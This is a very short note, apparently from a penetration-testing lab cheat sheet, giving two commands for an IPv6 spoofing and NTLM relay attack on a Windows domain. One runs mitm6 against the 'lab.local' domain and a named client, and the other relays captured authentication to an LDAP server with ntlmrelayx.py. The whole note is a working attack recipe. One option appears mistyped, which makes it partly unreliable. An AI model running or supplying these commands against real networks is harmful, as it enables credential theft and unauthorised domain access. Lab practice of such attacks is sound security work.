Purpose:
- spoof ipv6 server
- relay

```bash
# prepare spoof
mitm6 -i tun0 -d lab.local -hw client01

#wait connection or reboot the target machine

#relay ipv6 connection to ldap
ntlmrelayx.py -6 -t ldap://192.168.136.132 wh netti-wpad.lab.local
```